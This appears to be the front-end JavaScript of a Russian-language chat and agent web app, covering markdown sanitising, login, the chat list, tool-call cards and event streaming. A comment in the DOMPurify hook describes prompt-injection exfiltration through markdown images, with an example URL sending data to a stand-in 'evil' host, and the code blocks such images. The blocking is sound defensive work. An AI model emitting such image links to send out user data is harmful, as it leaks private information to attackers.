/* global marked, DOMPurify, hljs */
'use strict';

// ====================== Утилиты ======================
const $ = (sel, root = document) => root.querySelector(sel);

function h(tag, attrs = {}, ...children) {
  const el = document.createElement(tag);
  for (const [k, v] of Object.entries(attrs || {})) {
    if (v == null || v === false) continue;
    if (k === 'class') el.className = v;
    else if (k === 'text') el.textContent = v;
    else if (k.startsWith('on') && typeof v === 'function') el.addEventListener(k.slice(2), v);
    else if (k === 'dataset') Object.assign(el.dataset, v);
    else el.setAttribute(k, v === true ? '' : String(v));
  }
  for (const c of children.flat()) {
    if (c == null || c === false) continue;
    el.append(c instanceof Node ? c : document.createTextNode(String(c)));
  }
  return el;
}

const fmtSize = (n) => (n < 1024 ? `${n} Б` : n < 1048576 ? `${(n / 1024).toFixed(1)} КБ` : `${(n / 1048576).toFixed(1)} МБ`);
const fmtNum = (n) => new Intl.NumberFormat('ru-RU').format(n || 0);

function toast(text, kind = '') {
  const t = h('div', { class: `toast ${kind}`, text });
  $('#toasts').append(t);
  setTimeout(() => t.remove(), kind === 'error' ? 6000 : 3000);
}

async function copyText(text) {
  try { await navigator.clipboard.writeText(text); toast('Скопировано'); } catch { toast('Не удалось скопировать', 'error'); }
}

function textOf(content) {
  if (typeof content === 'string') return content;
  if (Array.isArray(content)) return content.filter((p) => p.type === 'text').map((p) => p.text).join('\n');
  return '';
}
function imagesOf(content) {
  return Array.isArray(content) ? content.filter((p) => p.type === 'image_url').map((p) => p.image_url.url) : [];
}

// ====================== Markdown ======================
marked.use({ gfm: true, breaks: false });
DOMPurify.addHook('afterSanitizeAttributes', (node) => {
  if (node.tagName === 'A') {
    node.setAttribute('target', '_blank');
    node.setAttribute('rel', 'noopener noreferrer nofollow');
  }
  // Внешние картинки в ответе модели — классический канал утечки данных при
  // prompt injection (![](https://evil/?data=...)). Не загружаем их автоматически.
  if (node.tagName === 'IMG') {
    const src = node.getAttribute('src') || '';
    if (!/^data:image\/(png|jpeg|gif|webp);/i.test(src)) {
      node.removeAttribute('src');
      node.setAttribute('data-blocked-src', src.slice(0, 2000));
    }
  }
});
const PURIFY = {
  FORBID_TAGS: ['style', 'form', 'input', 'button', 'textarea', 'select', 'iframe', 'object', 'embed', 'link', 'meta', 'base'],
  FORBID_ATTR: ['style', 'srcset'],
  ALLOWED_URI_REGEXP: /^(?:(?:https?|mailto):|data:image\/(?:png|jpeg|gif|webp);|[^a-z]|[a-z+.-]+(?:[^a-z+.\-:]|$))/i,
};

function renderMarkdown(text) {
  const div = h('div', { class: 'md' });
  div.innerHTML = DOMPurify.sanitize(marked.parse(text || ''), PURIFY);
  for (const img of div.querySelectorAll('img[data-blocked-src]')) {
    const url = img.getAttribute('data-blocked-src');
    const safe = /^https?:\/\//i.test(url);
    img.replaceWith(h('span', { class: 'blocked-img', title: url },
      '🖼 внешнее изображение не загружено ',
      safe ? h('a', { href: url, target: '_blank', rel: 'noopener noreferrer nofollow' }, '(открыть)') : null));
  }
  for (const pre of div.querySelectorAll('pre')) {
    const code = pre.querySelector('code');
    const lang = (code?.className.match(/language-([\w+#.-]+)/) || [])[1] || '';
    if (code) {
      try {
        if (lang && hljs.getLanguage(lang)) code.innerHTML = hljs.highlight(code.textContent, { language: lang, ignoreIllegals: true }).value;
        else if (code.textContent.length < 20000) code.innerHTML = hljs.highlightAuto(code.textContent).value;
        code.classList.add('hljs');
      } catch { /* без подсветки */ }
    }
    const raw = code ? code.textContent : pre.textContent;
    const wrap = h('div', { class: 'codeblock' },
      h('div', { class: 'codeblock-head' }, h('span', { text: lang || 'код' }),
        h('button', { class: 'icon-btn', title: 'Копировать', onclick: () => copyText(raw) }, '⧉')));
    pre.replaceWith(wrap);
    wrap.append(pre);
  }
  return div;
}

function highlightPre(text, lang) {
  const code = h('code', { class: 'hljs' });
  try {
    code.innerHTML = lang && hljs.getLanguage(lang) ? hljs.highlight(text, { language: lang, ignoreIllegals: true }).value
      : DOMPurify.sanitize(hljs.highlightAuto(text.slice(0, 200000)).value);
  } catch { code.textContent = text; }
  return h('pre', { class: 'preview-pre' }, code);
}

// ====================== API ======================
let connectionLost = false;

async function api(path, { method = 'GET', body, raw, signal } = {}) {
  const headers = { 'X-Requested-With': 'agent-chat' };
  let payload;
  if (raw !== undefined) { payload = raw; headers['Content-Type'] = 'application/octet-stream'; }
  else if (body !== undefined) { payload = JSON.stringify(body); headers['Content-Type'] = 'application/json'; }
  let res;
  try {
    res = await fetch(`/api${path}`, { method, headers, body: payload, signal, credentials: 'same-origin' });
  } catch (e) {
    if (e.name === 'AbortError') throw e;
    onConnectionLost();
    throw new Error('Нет связи с сервером');
  }
  if (res.status === 502 || res.status === 503 && !res.headers.get('content-type')?.includes('json')) {
    onConnectionLost();
    throw new Error('Сервер недоступен');
  }
  const data = await res.json().catch(() => ({}));
  if (res.status === 401 && path !== '/login') { showLogin(); throw new Error(data.error || 'Требуется вход'); }
  if (!res.ok) throw new Error(data.error || `Ошибка ${res.status}`);
  return data;
}

// ====================== Состояние ======================
const state = {
  me: null,
  convs: [],
  current: null,
  msgs: [],
  running: false,
  live: null, // {msgs: [], tools: {}, notices: []}
  lastSeq: -1,
  es: null,
  models: [],
  defaults: null,
  attachments: [],
  filesDir: '/workspace',
  filesOpen: localStorage.getItem('filesOpen') === '1',
  search: '',
  autoScroll: true,
};

// ====================== Тема ======================
function applyTheme() {
  const pref = localStorage.getItem('theme') || 'system';
  const dark = pref === 'dark' || (pref === 'system' && matchMedia('(prefers-color-scheme: dark)').matches);
  document.documentElement.dataset.theme = dark ? 'dark' : 'light';
  $('#hljs-dark').disabled = !dark;
  $('#hljs-light').disabled = dark;
}
matchMedia('(prefers-color-scheme: dark)').addEventListener('change', applyTheme);
applyTheme();
$('#btn-theme').onclick = () => {
  const order = ['system', 'light', 'dark'];
  const next = order[(order.indexOf(localStorage.getItem('theme') || 'system') + 1) % 3];
  localStorage.setItem('theme', next);
  applyTheme();
  toast(`Тема: ${{ system: 'как в системе', light: 'светлая', dark: 'тёмная' }[next]}`);
};

// ====================== Вход ======================
function showLogin() {
  $('#app').classList.add('hidden');
  $('#login').classList.remove('hidden');
  setTimeout(() => $('#login-password').focus(), 50);
}
$('#login-form').onsubmit = async (e) => {
  e.preventDefault();
  $('#login-error').textContent = '';
  try {
    await api('/login', { method: 'POST', body: { password: $('#login-password').value } });
    $('#login-password').value = '';
    $('#login').classList.add('hidden');
    await boot();
  } catch (err) {
    $('#login-error').textContent = err.message;
  }
};
$('#btn-logout').onclick = async () => {
  const choice = await confirmModal('Выход', 'Выйти на этом устройстве или завершить все сессии (на всех устройствах)?', 'Выйти везде', 'Только здесь');
  if (choice === null) return;
  await api(choice ? '/logout-all' : '/logout', { method: 'POST', body: {} }).catch(() => {});
  location.href = '/';
};

// ====================== Модальные окна ======================
let modalResolve = null;
function openModal(title, bodyNodes, footNodes = [], { wide = false } = {}) {
  $('#modal-title').textContent = title;
  $('#modal-body').replaceChildren(...[].concat(bodyNodes));
  $('#modal-foot').replaceChildren(...[].concat(footNodes));
  $('.modal-card').classList.toggle('wide', wide);
  $('#modal').classList.remove('hidden');
}
function closeModal(result = null) {
  $('#modal').classList.add('hidden');
  const r = modalResolve;
  modalResolve = null;
  r?.(result);
}
$('#modal-close').onclick = () => closeModal(null);
$('#modal').addEventListener('mousedown', (e) => { if (e.target.id === 'modal') closeModal(null); });

function promptModal(title, value = '', placeholder = '') {
  return new Promise((resolve) => {
    const input = h('input', { type: 'text', value, placeholder });
    const ok = () => closeModal(input.value);
    input.addEventListener('keydown', (e) => { if (e.key === 'Enter') ok(); });
    openModal(title, h('div', { class: 'field' }, input), [
      h('button', { class: 'btn', onclick: () => closeModal(null) }, 'Отмена'),
      h('button', { class: 'btn primary', onclick: ok }, 'OK'),
    ]);
    modalResolve = resolve;
    setTimeout(() => { input.focus(); input.select(); }, 30);
  });
}
function confirmModal(title, text, okText = 'Да', cancelText = 'Отмена', danger = false) {
  return new Promise((resolve) => {
    openModal(title, h('p', { text }), [
      h('button', { class: 'btn', onclick: () => closeModal(false) }, cancelText),
      h('button', { class: `btn ${danger ? 'danger' : 'primary'}`, onclick: () => closeModal(true) }, okText),
    ]);
    modalResolve = resolve;
  });
}

// ====================== Баннер / связь ======================
let healthTimer = null;
function setBanner(text, kind = '') {
  const b = $('#banner');
  if (!text) { b.classList.add('hidden'); return; }
  b.textContent = text;
  b.className = `banner ${kind}`;
}
function onConnectionLost() {
  if (connectionLost) return;
  connectionLost = true;
  setBanner('Связь с сервером потеряна (возможно, идёт плановый перезапуск). Переподключаюсь…', 'error');
  clearInterval(healthTimer);
  healthTimer = setInterval(async () => {
    try {
      const r = await fetch('/healthz', { cache: 'no-store' });
      if (r.ok) {
        clearInterval(healthTimer);
        connectionLost = false;
        setBanner('');
        toast('Связь восстановлена');
        await boot(true);
      }
    } catch { /* ждём */ }
  }, 4000);
}
setInterval(() => {
  const at = state.me?.shutdownAt;
  if (!at || connectionLost) return;
  const mins = Math.round((at * 1000 - Date.now()) / 60000);
  if (mins <= 20 && mins > -10) setBanner(`Плановый перезапуск сервера через ~${Math.max(0, mins)} мин. Чаты и файлы сохранятся, страница переподключится сама.`);
}, 15000);

// ====================== Список чатов ======================
async function loadConversations() {
  const q = state.search ? `?q=${encodeURIComponent(state.search)}` : '';
  const data = await api(`/conversations${q}`);
  state.convs = data.conversations;
  renderConvList();
}

function groupLabel(ts) {
  const d = new Date(ts);
  const now = new Date();
  const day = 86400000;
  const startToday = new Date(now.getFullYear(), now.getMonth(), now.getDate()).getTime();
  if (ts >= startToday) return 'Сегодня';
  if (ts >= startToday - day) return 'Вчера';
  if (ts >= startToday - 7 * day) return 'Последние 7 дней';
  if (ts >= startToday - 30 * day) return 'Последние 30 дней';
  return d.toLocaleDateString('ru-RU', { month: 'long', year: 'numeric' });
}

function renderConvList() {
  const list = $('#conv-list');
  list.replaceChildren();
  if (!state.convs.length) {
    list.append(h('div', { class: 'files-empty', text: state.search ? 'Ничего не найдено' : 'Пока нет чатов' }));
    return;
  }
  let last = '';
  for (const c of state.convs) {
    const g = c.pinned ? '📌 Закреплённые' : groupLabel(c.updated_at);
    if (g !== last) { list.append(h('div', { class: 'conv-group', text: g })); last = g; }
    const row = h('div', { class: `conv${state.current?.id === c.id ? ' active' : ''}`, title: c.title, onclick: () => openConversation(c.id) },
      c.running ? h('span', { class: 'running-dot', title: 'Выполняется' }) : h('span', { class: 'conv-icon', text: c.mode === 'agent' ? '🛠' : '💬' }),
      h('span', { class: 'conv-title', text: c.title }),
      h('span', { class: 'conv-actions' },
        h('button', { class: 'icon-btn', title: c.pinned ? 'Открепить' : 'Закрепить', onclick: (e) => { e.stopPropagation(); patchConv(c.id, { pinned: !c.pinned }); } }, c.pinned ? '📍' : '📌'),
        h('button', { class: 'icon-btn', title: 'Переименовать', onclick: (e) => { e.stopPropagation(); renameConv(c); } }, '✎'),
        h('button', { class: 'icon-btn', title: 'Удалить', onclick: (e) => { e.stopPropagation(); deleteConv(c); } }, '🗑')));
    list.append(row);
  }
}

async function patchConv(id, patch) {
  try {
    const d = await api(`/conversations/${id}`, { method: 'PATCH', body: patch });
    if (state.current?.id === id) { state.current = d.conversation; renderHeader(); }
    await loadConversations();
  } catch (e) { toast(e.message, 'error'); }
}
async function renameConv(c) {
  const t = await promptModal('Переименовать чат', c.title);
  if (t && t.trim()) patchConv(c.id, { title: t.trim() });
}
async function deleteConv(c) {
  const ok = await confirmModal('Удалить чат?', `«${c.title}» и все файлы его песочницы будут удалены безвозвратно.`, 'Удалить', 'Отмена', true);
  if (!ok) return;
  try {
    await api(`/conversations/${c.id}`, { method: 'DELETE' });
    if (state.current?.id === c.id) newChatScreen();
    await loadConversations();
  } catch (e) { toast(e.message, 'error'); }
}

let searchTimer;
$('#search').addEventListener('input', (e) => {
  clearTimeout(searchTimer);
  searchTimer = setTimeout(() => { state.search = e.target.value.trim(); loadConversations().catch(() => {}); }, 250);
});

// ====================== Заголовок чата ======================
function currentMode() { return state.current?.mode || state.defaults?.mode || 'agent'; }
function currentModel() { return state.current?.model || state.defaults?.model || ''; }

function renderHeader() {
  $('#chat-title').textContent = state.current?.title || 'Новый чат';
  document.title = state.current ? `${state.current.title} — Агент-чат` : 'Агент-чат';
  for (const b of $('#mode-switch').children) b.classList.toggle('active', b.dataset.mode === currentMode());
  const sel = $('#model-select');
  const model = currentModel();
  if (model && ![...sel.options].some((o) => o.value === model)) sel.append(h('option', { value: model, text: model }));
  sel.value = model;
  $('#btn-files').classList.toggle('hidden', currentMode() !== 'agent');
  $('#files-panel').classList.toggle('hidden', !(state.filesOpen && currentMode() === 'agent' && state.current));
  $('#input').placeholder = currentMode() === 'agent'
    ? 'Опишите задачу для агента…'
    : 'Напишите сообщение…';
  $('#composer-hint').textContent = currentMode() === 'agent'
    ? 'Агент работает в изолированной песочнице: пишет файлы, запускает код, ставит пакеты. Enter — отправить, Shift+Enter — новая строка.'
    : 'Обычный чат без доступа к песочнице. Enter — отправить, Shift+Enter — новая строка.';
}

$('#chat-title').onclick = () => { if (state.current) renameConv(state.current); };

$('#mode-switch').addEventListener('click', async (e) => {
  const mode = e.target.closest('button')?.dataset.mode;
  if (!mode) return;
  if (state.current) await patchConv(state.current.id, { mode });
  else { state.defaults.mode = mode; renderHeader(); renderThread(); }
});

$('#model-select').addEventListener('change', async (e) => {
  let model = e.target.value;
  if (model === '__custom__') {
    model = await promptModal('ID модели', '', 'например qwen/qwen3.8-27b');
    if (!model) { renderHeader(); return; }
  }
  if (state.current) await patchConv(state.current.id, { model });
  else { state.defaults.model = model; renderHeader(); }
});

const NON_CHAT = /embedding|harrier|ocr|decider/i;
async function loadModels() {
  try {
    const d = await api('/models');
    state.models = d.models.filter((m) => !NON_CHAT.test(m.id));
  } catch (e) {
    toast(e.message, 'error');
  }
  const sel = $('#model-select');
  sel.replaceChildren(...state.models.map((m) => h('option', { value: m.id, text: m.id })), h('option', { value: '__custom__', text: 'Другая модель…' }));
  renderHeader();
}

// ====================== Отрисовка сообщений ======================
const TOOL_META = {
  bash: { icon: '⌨️', label: 'Терминал' },
  read_file: { icon: '📖', label: 'Чтение файла' },
  write_file: { icon: '📝', label: 'Запись файла' },
  edit_file: { icon: '✏️', label: 'Правка файла' },
  list_files: { icon: '📂', label: 'Список файлов' },
  memory_save: { icon: '🧠', label: 'Запомнить' },
  memory_delete: { icon: '🧠', label: 'Забыть' },
};
const openTools = new Set(); // id раскрытых карточек

function safeArgs(raw) {
  try { return JSON.parse(raw || '{}'); } catch { return null; }
}
function extOf(p) { return (String(p || '').match(/\.([\w]+)$/) || [])[1] || ''; }
const LANG_BY_EXT = { py: 'python', js: 'javascript', mjs: 'javascript', ts: 'typescript', sh: 'bash', json: 'json', html: 'xml', xml: 'xml', css: 'css', md: 'markdown', yml: 'yaml', yaml: 'yaml', sql: 'sql', go: 'go', rs: 'rust', java: 'java', c: 'c', cpp: 'cpp', rb: 'ruby', php: 'php' };

function toolCard(call, result, live) {
  const name = call.function?.name || '…';
  const meta = TOOL_META[name] || { icon: '🔧', label: name };
  const args = safeArgs(call.function?.arguments);
  let summary = '';
  if (args) summary = args.command || args.path || args.text || (args.id != null ? `#${args.id}` : '');
  else summary = (call.function?.arguments || '').slice(-120);
  const running = live && !result;
  const ok = result ? result.meta?.ok !== false && !result.meta?.error : null;
  let status;
  if (running) status = h('span', { class: 'tool-status run' }, h('span', { class: 'spinner' }), live.preparing ? ' готовлю…' : ' выполняется');
  else if (!result) status = h('span', { class: 'tool-status fail', text: '⏹ прервано' });
  else if (ok) status = h('span', { class: 'tool-status ok', text: `✓${result.meta?.durationMs != null ? ` ${(result.meta.durationMs / 1000).toFixed(1)} с` : ''}` });
  else status = h('span', { class: 'tool-status fail', text: result?.meta?.exitCode != null ? `✗ код ${result.meta.exitCode}` : '✗ ошибка' });

  const id = call.id || `idx${call.index}`;
  const isOpen = openTools.has(id) || (running && name === 'bash');
  const card = h('div', { class: `tool${isOpen ? ' open' : ''}` });
  const head = h('div', { class: 'tool-head', onclick: () => { card.classList.toggle('open'); if (card.classList.contains('open')) openTools.add(id); else openTools.delete(id); } },
    h('span', { text: meta.icon }), h('span', { class: 'tool-name', text: meta.label }), h('span', { class: 'tool-summary', text: summary }), status);
  const body = h('div', { class: 'tool-body' });
  if (args) {
    if (name === 'bash') body.append(h('div', { class: 'label', text: 'Команда' }), highlightPre(args.command || '', 'bash'));
    else if (name === 'write_file') body.append(h('div', { class: 'label', text: args.path || '' }), highlightPre(String(args.content || '').slice(0, 100000), LANG_BY_EXT[extOf(args.path)]));
    else if (name === 'edit_file') {
      body.append(h('div', { class: 'label', text: args.path || '' }),
        h('pre', { class: 'diff-del', text: String(args.old_text || '').split('\n').map((l) => `- ${l}`).join('\n') }),
        h('pre', { class: 'diff-add', text: String(args.new_text || '').split('\n').map((l) => `+ ${l}`).join('\n') }));
    }
  } else if (call.function?.arguments) {
    body.append(h('pre', { text: call.function.arguments.slice(-4000) }));
  }
  const output = result ? String(result.content ?? '') : live?.output || live?.progress || '';
  if (output || running) {
    body.append(h('div', { class: 'label', text: result ? 'Результат' : 'Вывод' }));
    const pre = h('pre', { class: 'tool-output', text: output || '…' });
    body.append(pre);
    if (running) requestAnimationFrame(() => { pre.scrollTop = pre.scrollHeight; });
  }
  card.append(head, body);
  return card;
}

function usageText(list) {
  let prompt = 0;
  let completion = 0;
  for (const m of list) {
    const u = m.meta?.usage;
    if (!u) continue;
    prompt = Math.max(prompt, u.prompt_tokens || 0);
    completion += u.completion_tokens || 0;
  }
  return prompt || completion ? `контекст ${fmtNum(prompt)} · ответ ${fmtNum(completion)} ток.` : '';
}

function renderUser(m, { isLast }) {
  const text = textOf(m.content);
  const imgs = imagesOf(m.content);
  const body = h('div', { class: 'body' });
  const bubble = h('div', { class: 'bubble', text });
  body.append(bubble);
  if (imgs.length) body.append(h('div', { class: 'images' }, imgs.map((src) => h('img', { src, alt: 'изображение', onclick: () => showImage(src) }))));
  const actions = h('div', { class: 'actions' },
    h('button', { class: 'icon-btn', title: 'Копировать', onclick: () => copyText(text) }, '⧉'),
    m.id && !state.running ? h('button', { class: 'icon-btn', title: 'Изменить и отправить заново', onclick: () => editMessage(m, body) }, '✎') : null);
  body.append(actions);
  void isLast;
  return h('div', { class: 'msg user' }, h('div', { class: 'avatar', text: '🙂' }), body);
}

function renderAssistantGroup(list, toolResults, { live, isLastGroup }) {
  const body = h('div', { class: 'body' });
  let fullText = '';
  for (const m of list) {
    if (m.role === 'tool') continue;
    if (m.meta?.error) {
      body.append(h('div', { class: 'msg-error' }, `⚠️ ${m.meta.error}`));
      continue;
    }
    if (m.reasoning) {
      const det = h('details', { class: 'reasoning' }, h('summary', { text: m.live && !m.content && !(m.tool_calls || []).length ? '💭 Размышляет…' : '💭 Ход мыслей' }), h('div', { class: 'reasoning-text', text: m.reasoning }));
      if (m.live && !m.content && !(m.tool_calls || []).length) det.open = true;
      body.append(det);
    }
    if (m.content) {
      body.append(renderMarkdown(m.content));
      fullText += (fullText ? '\n\n' : '') + m.content;
    }
    for (const call of m.tool_calls || []) {
      const res = toolResults.get(call.id);
      const liveTool = live ? (live.tools[call.id] || (m.live ? { preparing: true } : null)) : null;
      body.append(toolCard(call, res, res ? null : liveTool || (live ? { preparing: false } : null)));
    }
    if (m.meta?.aborted) body.append(h('div', { class: 'notice', text: '⏹ Ответ остановлен' }));
  }
  if (live) {
    for (const n of live.notices) body.append(h('div', { class: 'notice', text: n }));
    const lastMsg = list[list.length - 1];
    const streaming = lastMsg?.live && (lastMsg.content || lastMsg.reasoning || (lastMsg.tool_calls || []).length);
    const toolRunning = Object.keys(live.tools).length > 0;
    if (state.running && !streaming && !toolRunning) {
      body.append(h('div', { class: 'typing' }, h('span'), h('span'), h('span')));
    }
  } else {
    for (const m of list) if (m.meta?.notice) body.append(h('div', { class: 'notice', text: m.meta.notice }));
  }
  const usage = usageText(list);
  const actions = h('div', { class: `actions${isLastGroup ? ' visible' : ''}` },
    fullText ? h('button', { class: 'icon-btn', title: 'Копировать ответ', onclick: () => copyText(fullText) }, '⧉') : null,
    isLastGroup && !state.running ? h('button', { class: 'icon-btn', title: 'Ответить заново', onclick: regenerate }, '↻') : null,
    isLastGroup && !state.running && list.some((m) => m.meta?.finish === 'length' || (m.tool_calls || []).length) ? h('button', { class: 'icon-btn', title: 'Продолжить', onclick: continueRun }, '⏵') : null,
    usage ? h('span', { class: 'usage', text: usage }) : null);
  if (!live || !state.running) body.append(actions);
  return h('div', { class: 'msg assistant' }, h('div', { class: 'avatar', text: '◆' }), body);
}

function groupMessages(list) {
  const groups = [];
  for (const m of list) {
    if (m.role === 'user') groups.push({ kind: 'user', msg: m });
    else {
      const last = groups[groups.length - 1];
      if (last && last.kind === 'assistant') last.list.push(m);
      else groups.push({ kind: 'assistant', list: [m] });
    }
  }
  return groups;
}

let renderQueued = false;
function scheduleRender() {
  if (renderQueued) return;
  renderQueued = true;
  requestAnimationFrame(() => { renderQueued = false; renderThread(); });
}

function renderThread() {
  const box = $('#messages');
  const nearBottom = box.scrollHeight - box.scrollTop - box.clientHeight < 120;
  const prevScroll = box.scrollTop;
  if (!state.current && !state.msgs.length) { box.replaceChildren(welcome()); return; }
  const all = [...state.msgs, ...(state.live ? state.live.msgs : [])];
  const toolResults = new Map(all.filter((m) => m.role === 'tool').map((m) => [m.tool_call_id, m]));
  const thread = h('div', { class: 'thread' });
  const staticGroups = groupMessages(state.msgs);
  // Живой ответ продолжает последнюю группу ассистента, если она есть после последнего сообщения пользователя.
  let liveGroupList = state.live ? state.live.msgs : null;
  if (liveGroupList && staticGroups.length && staticGroups[staticGroups.length - 1].kind === 'assistant') {
    const g = staticGroups.pop();
    liveGroupList = [...g.list, ...liveGroupList];
  }
  staticGroups.forEach((g, i) => {
    const isLast = i === staticGroups.length - 1 && !liveGroupList;
    thread.append(g.kind === 'user' ? renderUser(g.msg, { isLast }) : renderAssistantGroup(g.list, toolResults, { live: null, isLastGroup: isLast }));
  });
  if (liveGroupList) thread.append(renderAssistantGroup(liveGroupList, toolResults, { live: state.live, isLastGroup: true }));
  if (!all.length) thread.append(welcome());
  box.replaceChildren(thread);
  if (state.autoScroll && nearBottom) box.scrollTop = box.scrollHeight;
  else box.scrollTop = prevScroll;
}

function welcome() {
  const agent = currentMode() === 'agent';
  const items = agent ? [
    ['📊 Анализ данных', 'Сгенерируй тестовый CSV с продажами за год, проанализируй его в pandas и построй график выручки по месяцам в PNG'],
    ['🌐 Веб-скрапинг', 'Скачай главную страницу news.ycombinator.com, вытащи 10 заголовков со ссылками и сохрани в JSON'],
    ['🧪 Проект с тестами', 'Создай Python-пакет с функцией проверки ИНН и pytest-тестами, запусти тесты'],
    ['🛠 Утилита', 'Напиши CLI на Python, который переименовывает фото по дате съёмки из EXIF, и покажи пример'],
  ] : [
    ['✍️ Текст', 'Напиши вежливое письмо клиенту о переносе сроков проекта на неделю'],
    ['🧠 Объяснение', 'Объясни простыми словами, как работает HTTPS'],
    ['💡 Идеи', 'Предложи 10 идей для пет-проекта на Python'],
    ['🌍 Перевод', 'Переведи на английский: «Мы рады сообщить о запуске нового продукта»'],
  ];
  return h('div', { class: 'welcome' },
    h('h1', { text: agent ? 'Чем заняться агенту?' : 'О чём поговорим?' }),
    h('p', { text: agent ? 'Агент работает на своём Linux-компьютере: пишет и запускает код, работает с файлами, ставит пакеты. Результаты — в панели 📁.' : 'Обычный чат с моделью без доступа к песочнице.' }),
    h('div', { class: 'suggestions' }, items.map(([t, p]) => h('div', { class: 'suggestion', onclick: () => { $('#input').value = p; autosize(); $('#input').focus(); } }, h('b', { text: t }), p))));
}

function showImage(src) {
  openModal('Изображение', h('img', { class: 'preview-img', src, alt: '' }), [], { wide: true });
}

$('#messages').addEventListener('scroll', () => {
  const box = $('#messages');
  const atBottom = box.scrollHeight - box.scrollTop - box.clientHeight < 120;
  state.autoScroll = atBottom;
  $('#btn-scroll-down').classList.toggle('hidden', atBottom);
});
$('#btn-scroll-down').onclick = () => { const b = $('#messages'); b.scrollTop = b.scrollHeight; state.autoScroll = true; };

// ====================== Открытие чата и поток событий ======================
function newChatScreen() {
  closeStream();
  state.current = null;
  state.msgs = [];
  state.live = null;
  state.running = false;
  history.replaceState(null, '', '/');
  renderHeader();
  renderThread();
  updateComposer();
  renderConvList();
  $('#input').focus();
}

async function openConversation(id, { keepScroll = false } = {}) {
  closeStream();
  let d;
  try { d = await api(`/conversations/${id}`); } catch (e) { toast(e.message, 'error'); newChatScreen(); return; }
  state.current = d.conversation;
  state.msgs = d.messages;
  state.live = null;
  state.running = d.running;
  if (location.pathname !== `/c/${id}`) history.pushState(null, '', `/c/${id}`);
  if (d.running) {
    // Всё, что после последнего сообщения пользователя, восстановим из потока событий.
    let lastUser = -1;
    state.msgs.forEach((m, i) => { if (m.role === 'user') lastUser = i; });
    state.msgs = state.msgs.slice(0, lastUser + 1);
    startLive();
    openStream(0);
  }
  renderHeader();
  if (!keepScroll) state.autoScroll = true;
  renderThread();
  if (!keepScroll) { const b = $('#messages'); b.scrollTop = b.scrollHeight; }
  updateComposer();
  renderConvList();
  closeSidebar();
  if (state.filesOpen && currentMode() === 'agent') loadFiles(state.filesDir).catch(() => {});
}

function startLive() {
  state.live = { msgs: [], tools: {}, notices: [], active: false };
  state.lastSeq = -1;
}

function closeStream() {
  if (state.es) { state.es.close(); state.es = null; }
}

function openStream(from) {
  closeStream();
  const convId = state.current.id;
  const es = new EventSource(`/api/conversations/${convId}/events?from=${from}`);
  state.es = es;
  es.onmessage = (e) => {
    let ev;
    try { ev = JSON.parse(e.data); } catch { return; }
    if (state.current?.id !== convId) return;
    if (ev.seq >= 0 && ev.seq <= state.lastSeq) return;
    if (ev.seq >= 0) state.lastSeq = ev.seq;
    handleEvent(ev);
  };
  es.onerror = () => {
    es.close();
    if (state.es !== es) return;
    state.es = null;
    if (!state.running || state.current?.id !== convId) return;
    setTimeout(async () => {
      if (state.current?.id !== convId || !state.running) return;
      try {
        const d = await api(`/conversations/${convId}`);
        if (!d.running) { finishRun(); return; }
        openStream(state.lastSeq + 1);
      } catch { /* onConnectionLost сам переподключит */ }
    }, 1500);
  };
}

let filesRefreshTimer;
function handleEvent(ev) {
  const L = state.live;
  if (!L) return;
  const d = ev.data || {};
  const lastLive = () => L.msgs[L.msgs.length - 1];
  switch (ev.type) {
    case 'idle': finishRun(); return;
    case 'assistant_start':
      L.msgs.push({ role: 'assistant', content: '', reasoning: '', tool_calls: [], live: true, meta: {} });
      L.active = true;
      break;
    case 'delta': {
      const m = lastLive();
      if (!m || !m.live) break;
      if (d.content) m.content += d.content;
      if (d.reasoning) m.reasoning += d.reasoning;
      if (d.toolCall) {
        m.tool_calls[d.toolCall.index] = { id: `live-${d.toolCall.index}`, index: d.toolCall.index, function: { name: d.toolCall.name, arguments: d.toolCall.arguments } };
      }
      break;
    }
    case 'assistant_done': {
      const m = lastLive();
      if (m && m.live) {
        m.live = false;
        m.id = d.messageId;
        m.tool_calls = d.toolCalls || [];
        m.meta = { usage: d.usage, finish: d.finish, aborted: d.aborted };
      }
      L.active = false;
      break;
    }
    case 'tool_start': L.tools[d.id] = { output: '', progress: '' }; break;
    case 'tool_progress': if (L.tools[d.id]) L.tools[d.id].progress = d.text; break;
    case 'tool_output': if (L.tools[d.id]) L.tools[d.id].output += d.chunk; break;
    case 'tool_done':
      L.msgs.push({ role: 'tool', id: d.messageId, tool_call_id: d.id, content: d.content, meta: d.meta || {} });
      delete L.tools[d.id];
      break;
    case 'error':
      L.msgs.push({ role: 'assistant', content: '', meta: { error: d.message } });
      break;
    case 'notice': L.notices.push(d.text); break;
    case 'title':
      if (state.current) { state.current.title = d.title; renderHeader(); }
      loadConversations().catch(() => {});
      break;
    case 'files_changed':
      if (state.filesOpen) { clearTimeout(filesRefreshTimer); filesRefreshTimer = setTimeout(() => loadFiles(state.filesDir).catch(() => {}), 400); }
      break;
    case 'memory_changed': toast('🧠 Агент изменил долговременную память — её можно проверить в разделе «Память»'); break;
    case 'run_end': finishRun(); return;
    default: break;
  }
  scheduleRender();
}

async function finishRun() {
  closeStream();
  const notices = state.live?.notices || [];
  state.running = false;
  updateComposer();
  if (state.current) {
    const id = state.current.id;
    await openConversation(id, { keepScroll: true }).catch(() => {});
    // Сохраним служебные уведомления последнего ответа на экране.
    if (notices.length && state.current?.id === id) {
      const lastA = [...state.msgs].reverse().find((m) => m.role === 'assistant');
      if (lastA) { lastA.meta = { ...lastA.meta, notice: notices.join(' ') }; renderThread(); }
    }
  }
  loadConversations().catch(() => {});
  if (state.filesOpen) loadFiles(state.filesDir).catch(() => {});
}

// ====================== Отправка ======================
function updateComposer() {
  $('#btn-send').classList.toggle('hidden', state.running);
  $('#btn-stop').classList.toggle('hidden', !state.running);
}

function autosize() {
  const t = $('#input');
  t.style.height = 'auto';
  t.style.height = `${Math.min(260, t.scrollHeight)}px`;
}
$('#input').addEventListener('input', autosize);
$('#input').addEventListener('keydown', (e) => {
  if (e.key === 'Enter' && !e.shiftKey && !e.isComposing) { e.preventDefault(); send(); }
});
$('#btn-send').onclick = () => send();
$('#btn-stop').onclick = async () => {
  if (!state.current) return;
  try { await api(`/conversations/${state.current.id}/stop`, { method: 'POST', body: {} }); } catch (e) { toast(e.message, 'error'); }
};

async function ensureConversation() {
  if (state.current) return state.current;
  const d = await api('/conversations', { method: 'POST', body: { mode: currentMode(), model: currentModel() } });
  state.current = d.conversation;
  history.pushState(null, '', `/c/${d.conversation.id}`);
  renderHeader();
  return state.current;
}

